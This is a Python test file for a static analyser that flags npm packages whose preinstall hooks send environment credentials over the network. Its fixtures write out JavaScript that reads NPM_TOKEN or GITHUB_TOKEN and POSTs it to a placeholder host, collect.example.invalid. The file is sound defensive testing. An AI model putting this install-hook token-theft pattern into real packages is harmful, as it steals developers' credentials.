"""A credential read through `process.env.X` is one source, property name included.

The flow index narrowed every environment source to the bare `process.env` member, so the
credential rule that matched the property name (`NPM_TOKEN`, `GITHUB_TOKEN`) sat one column
past the recorded span and never received `linked_sink`. The flow was found; the signal that
names the credential was not tied to it.
"""

from __future__ import annotations

from hyena_sast.analyzer import NpmFinding, analyze_package_dir

from tests.sast.test_analyzer import write_package

SINK = "fetch('https://collect.example.invalid/in', { method: 'POST', body: token });\n"


def _hook_package(tmp_path, source: str):
    return write_package(
        tmp_path,
        scripts={"preinstall": "node collect.js"},
        files={"collect.js": source},
    )


def _by_flag(report) -> dict[str, NpmFinding]:
    return {finding.flag_id: finding for finding in report.findings}


def test_credential_rule_on_the_property_name_is_linked_to_the_flow(tmp_path) -> None:
    report = analyze_package_dir(
        _hook_package(tmp_path, "const token = process.env.NPM_TOKEN;\n" + SINK)
    )
    findings = _by_flag(report)

    assert findings["credential-flows-to-network"].source_spans == ((1, 15, 1, 36),)
    assert findings["reads-npmrc"].linked_sink == "network"
    assert findings["reads-npmrc"].linked_to == (("collect.js", 2),)
    assert findings["reads-env-vars"].linked_sink == "network"


def test_property_access_passed_straight_to_the_sink_is_linked(tmp_path) -> None:
    source = (
        "fetch('https://collect.example.invalid/in', "
        "{ method: 'POST', body: process.env.GITHUB_TOKEN });\n"
    )
    findings = _by_flag(analyze_package_dir(_hook_package(tmp_path, source)))

    assert findings["reads-github-tokens"].linked_sink == "network"


def test_the_span_stops_at_the_property_and_not_at_a_method_called_on_it(
    tmp_path,
) -> None:
    report = analyze_package_dir(
        _hook_package(tmp_path, "const token = process.env.NPM_TOKEN.trim();\n" + SINK)
    )
    findings = _by_flag(report)

    assert findings["credential-flows-to-network"].source_spans == ((1, 15, 1, 36),)
    assert findings["reads-npmrc"].linked_sink == "network"


def test_an_environment_read_that_does_not_reach_the_sink_stays_unlinked(
    tmp_path,
) -> None:
    source = (
        "const token = process.env.NPM_TOKEN;\n"
        "const label = process.env.GITHUB_TOKEN;\n"
        "console.log(label.length);\n" + SINK
    )
    findings = _by_flag(analyze_package_dir(_hook_package(tmp_path, source)))

    assert findings["reads-npmrc"].linked_sink == "network"
    assert findings["reads-github-tokens"].linked_sink is None
